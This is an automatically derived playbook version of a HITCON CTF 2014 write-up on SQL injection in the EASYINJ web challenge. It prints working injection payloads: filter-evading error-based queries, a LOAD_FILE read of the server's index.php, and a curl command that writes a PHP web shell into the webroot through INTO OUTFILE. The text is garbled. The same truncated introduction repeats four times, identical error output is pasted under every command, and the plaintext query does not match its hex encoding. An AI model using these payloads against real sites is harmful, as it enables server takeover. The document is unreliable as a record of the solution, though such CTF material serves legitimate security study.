# HITCON CTF 2014: EASYINJ

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-62A1B6CFCB44913F`
> Repository: ctfs/write-ups-2014
> Original path: hitcon-ctf-2014/easyinj/README.md
> Source: https://github.com/ctfs/write-ups-2014/blob/b02bcbb2737907dd0aa39c5d4df1d1e270958f54/hitcon-ctf-2014/easyinj/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Hitcon CTF 2014
**Difficulty:** 

## Description

When accessing the URL posted in the description, we are immediately forwarded to http://{target_ip}:10653/index.php?ip={your public IP address here}, which displays the output of phpinfo(). As there is just one parameter, and the name of the challenge indicates this might be some sort of injection challenge, the first obvious step is to check for MySQL injection. Loading http://{target_ip}:10653/index.php?ip=' shows the following error message: Now that we know there’s SQL injection, what useful things can we do with this? We can’t see any output of the query, other than the error messages, so things like UNION SELECT won’t be any use. After trying a few things, I found that certain keywo

## Concept

When accessing the URL posted in the description, we are immediately forwarded to http://{target_ip}:10653/index.php?ip={your public IP address here}, which displays the output of phpinfo(). As there is just one parameter, and the name of the challenge indicates this might be some sort of injection challenge, the first obvious step is to check for MySQL injection. Loading http://{target_ip}:10653/index.php?ip=' shows the following error message: Now that we know there’s SQL injection, what useful things can we do with this? We can’t see any output of the query, other than the error messages, so things like UNION SELECT won’t be any use. After trying a few things, I found that certain keywo

## Objective

Reproduce the documented solution for HITCON CTF 2014: EASYINJ and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write-up
- Write-up (command 2)
- Write-up (command 3)

## Tools

curl, file

## Phases

### analysis: Write-up

When accessing the URL posted in the description, we are immediately forwarded to http://{target_ip}:10653/index.php?ip={your public IP address here}, which displays the output of phpinfo(). As there is just one parameter, and the name of the challenge indicates this might be some sort of injection challenge, the first obvious step is to check for MySQL injection. Loading http://{target_ip}:10653/index.php?ip=' shows the following error message: Now that we know there’s SQL injection, what use

Documented artifact:
http://{target_ip}:10653/?ip='-(SSELECTELECT 1 FFROMROM (SSELECTELECT COUNT(1),CONCAT((SSELECTELECT 'test'),FLOOORR(RAANDND(0)*2)) x FFROMROM log GROUP BY x) t1)-'

**Expected:** Warning: PDO::query() [pdo.query]: SQLSTATE[42000]: Syntax error or access violation: 1064 You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near '''')' at line 1 in Z:\AppServ\www\index.php on line 43
...
Warning: PDO::query() [pdo.query]: SQLSTATE[42000]: Syntax error or access violation: 1064 You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near 'foobar')' at line 1 in Z:\AppServ\www\index.php on line 43
...
Warning: PDO::query() [pdo.query]: SQLSTATE[42000]: Syntax error or access violation: 1064 You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near 'fooSELECTbar')' at line 1 in Z:\AppServ\www\index.php on line 43
...
Warning: PDO::query() [pdo.query]: SQLSTATE[23000]: Integrity constraint violation: 1062 Duplicate entry 'test1' for key 1 in Z:\AppServ\www\index.php on line 43
...
Warning: PDO::query() [pdo.query]: SQLSTATE[21000]: Cardinality violation: 1242 Subquery returns more than 1 row in Z:\AppServ\www\index.php on line 43

### analysis: Write-up (command 2)

When accessing the URL posted in the description, we are immediately forwarded to http://{target_ip}:10653/index.php?ip={your public IP address here}, which displays the output of phpinfo(). As there is just one parameter, and the name of the challenge indicates this might be some sort of injection challenge, the first obvious step is to check for MySQL injection. Loading http://{target_ip}:10653/index.php?ip=' shows the following error message: Now that we know there’s SQL injection, what use

Documented artifact:
http://{target_ip}:10653/?ip='-(SSELECTELECT 1 FFROMROM (SSELECTELECT COUNT(1),CONCAT((SSELECTELECT LLOAD_FILEOAD_FILE(0x5a3a2f417070536572762f7777772f696e6465782e706870)),FLOOORR(RAANDND(0)*2)) x FFROMROM log GROUP BY x) t1)-'

**Expected:** Warning: PDO::query() [pdo.query]: SQLSTATE[42000]: Syntax error or access violation: 1064 You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near '''')' at line 1 in Z:\AppServ\www\index.php on line 43
...
Warning: PDO::query() [pdo.query]: SQLSTATE[42000]: Syntax error or access violation: 1064 You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near 'foobar')' at line 1 in Z:\AppServ\www\index.php on line 43
...
Warning: PDO::query() [pdo.query]: SQLSTATE[42000]: Syntax error or access violation: 1064 You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near 'fooSELECTbar')' at line 1 in Z:\AppServ\www\index.php on line 43
...
Warning: PDO::query() [pdo.query]: SQLSTATE[23000]: Integrity constraint violation: 1062 Duplicate entry 'test1' for key 1 in Z:\AppServ\www\index.php on line 43
...
Warning: PDO::query() [pdo.query]: SQLSTATE[21000]: Cardinality violation: 1242 Subquery returns more than 1 row in Z:\AppServ\www\index.php on line 43

### analysis: Write-up (command 3)

When accessing the URL posted in the description, we are immediately forwarded to http://{target_ip}:10653/index.php?ip={your public IP address here}, which displays the output of phpinfo(). As there is just one parameter, and the name of the challenge indicates this might be some sort of injection challenge, the first obvious step is to check for MySQL injection. Loading http://{target_ip}:10653/index.php?ip=' shows the following error message: Now that we know there’s SQL injection, what use

```bash
cat query.sql
SELECT '".shell_exec($_GET["x"])."";} ?>' INTO OUTFILE 'Z:/AppServ/www/log_guess^2/inject-this.php'

xxd -p < query.sql | tr -d '\n'
0x53454c45435420273c3f70687020696628697373657428245f4745545b2278225d29297b6563686f20223c7072653e222e7368656c6c5f6578656328245f4745545b2278225d292e223c2f7072653e223b7d203f3e2720494e544f204f555446494c4520275a3a2f417070536572762f7777772f6c6f675f67756573735e322f696e6a6563742d746869732e706870270a

curl -s "http://{target_ip}:10653/?ip=');SET @a=0x53454c45435420273c3f70687020696628697373657428245f4745545b2278225d29297b6563686f20223c7072653e222e7368656c6c5f6578656328245f4745545b2278225d292e223c2f7072653e223b7d203f3e2720494e544f204f555446494c4520275a3a2f417070536572762f7777772f6c6f675f67756573735e322f696e6a6563742d746869732e706870270a;PREPARE st FFROMROM @a;EXECUTE st;SSELECTELECT ('"
```

**Expected:** Warning: PDO::query() [pdo.query]: SQLSTATE[42000]: Syntax error or access violation: 1064 You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near '''')' at line 1 in Z:\AppServ\www\index.php on line 43
...
Warning: PDO::query() [pdo.query]: SQLSTATE[42000]: Syntax error or access violation: 1064 You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near 'foobar')' at line 1 in Z:\AppServ\www\index.php on line 43
...
Warning: PDO::query() [pdo.query]: SQLSTATE[42000]: Syntax error or access violation: 1064 You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near 'fooSELECTbar')' at line 1 in Z:\AppServ\www\index.php on line 43
...
Warning: PDO::query() [pdo.query]: SQLSTATE[23000]: Integrity constraint violation: 1062 Duplicate entry 'test1' for key 1 in Z:\AppServ\www\index.php on line 43
...
Warning: PDO::query() [pdo.query]: SQLSTATE[21000]: Cardinality violation: 1242 Subquery returns more than 1 row in Z:\AppServ\www\index.php on line 43

## Source

- Repository: `ctfs/write-ups-2014`
- Path: `hitcon-ctf-2014/easyinj/README.md`
- Commit: `b02bcbb2737907dd0aa39c5d4df1d1e270958f54`
- URL: https://github.com/ctfs/write-ups-2014/blob/b02bcbb2737907dd0aa39c5d4df1d1e270958f54/hitcon-ctf-2014/easyinj/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
